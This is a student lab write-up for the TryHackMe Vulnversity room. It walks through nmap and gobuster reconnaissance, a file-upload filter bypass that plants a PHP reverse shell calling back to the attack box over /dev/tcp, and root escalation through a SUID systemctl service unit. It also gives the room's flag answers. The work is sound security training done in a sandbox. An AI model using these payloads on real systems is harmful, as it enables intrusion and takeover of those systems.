# TryHackMe — Vulnversity Walkthrough

Penetration testing write-up for the [Vulnversity](https://tryhackme.com/room/vulnversity) room on TryHackMe, completed as Lab 5.

**Author:** Rania Batrisyia binti Abdul Rahim (52215125343) — Group L01-B04
**Lecturer:** Ts. Adani Kamal

## Overview

This lab walks through a full attack chain on a Linux web server: reconnaissance, directory enumeration, exploiting an unrestricted file upload to get a reverse shell, and privilege escalation via a misconfigured SUID binary.

All testing was carried out in TryHackMe's own sandboxed lab environment against a target provided by the platform — not against any system outside that lab.

## Methodology

1. **Reconnaissance** — `nmap` service/version scan to enumerate open ports.
2. **Enumeration** — `gobuster` directory brute-force to find hidden web paths.
3. **Exploitation** — bypass file-extension filtering on an upload form to drop a PHP reverse shell.
4. **Privilege Escalation** — abuse a SUID-enabled `/bin/systemctl` to escalate to root.

## Targets

| Machine | IP |
|---|---|
| Target (Task 1–3) | 10.48.139.12 |
| AttackBox (Task 1–3) | 10.48.161.148 |
| Target (Task 4–5, follow-up session) | 10.49.160.127 |
| AttackBox (Task 4–5, follow-up session) | 10.49.135.197 |

## Step-by-step

### 1. Reconnaissance

```bash
nmap -sV 10.48.139.12
```

| Port | Service | Version |
|---|---|---|
| 21 | ftp | vsftpd 3.0.5 |
| 22 | ssh | OpenSSH 8.2p1 Ubuntu |
| 139 | netbios-ssn | Samba smbd 4.6.2 |
| 445 | netbios-ssn | Samba smbd 4.6.2 |
| 3128 | http-proxy | squid http proxy 4.10 |
| 3333 | http | Apache httpd 2.4.41 (Ubuntu) |

The web server on the non-standard port **3333** was the focus of further enumeration.

### 2. Directory enumeration

```bash
gobuster dir -u http://10.48.139.12:3333 -w /usr/share/wordlists/dirbuster/directory-list-1.0.txt
```

Found:

```
/images   (301)
/css      (301)
/js       (301)
/internal (301)
```

`/internal` hosted a file-upload form at `/internal/index.php`.

### 3. Exploiting the upload filter

The form rejected `.php`, but accepted `.phtml` after testing a few alternative extensions (`.php3`, `.php4`, `.php5`, `.phtml`).

Reverse shell payload (`shell.phtml`):

```php
<?php exec("/bin/bash -c 'bash -i >& /dev/tcp/10.49.135.197/1234 0>&1'"); ?>
```

Listener on the AttackBox:

```bash
nc -lvnp 1234
```

After uploading `shell.phtml` and browsing to:

```
http://10.49.160.127:3333/internal/uploads/shell.phtml
```

...the listener caught an interactive shell as `www-data`.

User flag retrieval:

```bash
ls -la /home
cat /home/bill/user.txt
```

> **User:** bill
> **User flag:** `8bd7992fbe8a6ad22a63361004cfcedb`

### 4. Privilege escalation

Searched for SUID binaries:

```bash
find / -user root -perm -4000 -exec ls -ldb {} \; 2>/dev/null
```

`/bin/systemctl` stood out — a service-manager binary that should never carry the SUID bit.

Abused it by creating a temporary systemd service unit that copies the root flag out to a world-readable file:

```bash
TF=$(mktemp).service
echo '[Service]
Type=oneshot
ExecStart=/bin/sh -c "cat /root/root.txt > /tmp/flag.txt && chmod 777 /tmp/flag.txt"
[Install]
WantedBy=multi-user.target' > $TF
/bin/systemctl link $TF
/bin/systemctl enable --now $TF
cat /tmp/flag.txt
```

> **Notable SUID binary:** `/bin/systemctl`
> **Root flag:** `a58ff8579f0a9270368d33a9966c7fd5`

## Conclusion

Several small misconfigurations chained together into a full compromise:

- the web server ran on a non-default port (3333), found via Nmap;
- Gobuster uncovered a hidden `/internal` upload page;
- the upload filter blocked `.php` but allowed `.phtml`, enabling a reverse shell as `www-data`;
- a SUID-enabled `/bin/systemctl` allowed escalation straight to root.

### Mitigations

- Use a strict **allow-list** (not a deny-list) for upload extensions.
- Disable script execution in upload directories (e.g. via web server config).
- Regularly audit SUID binaries and remove the bit from anything that doesn't need it.

## Reference

- [TryHackMe — Vulnversity Room](https://tryhackme.com/room/vulnversity)
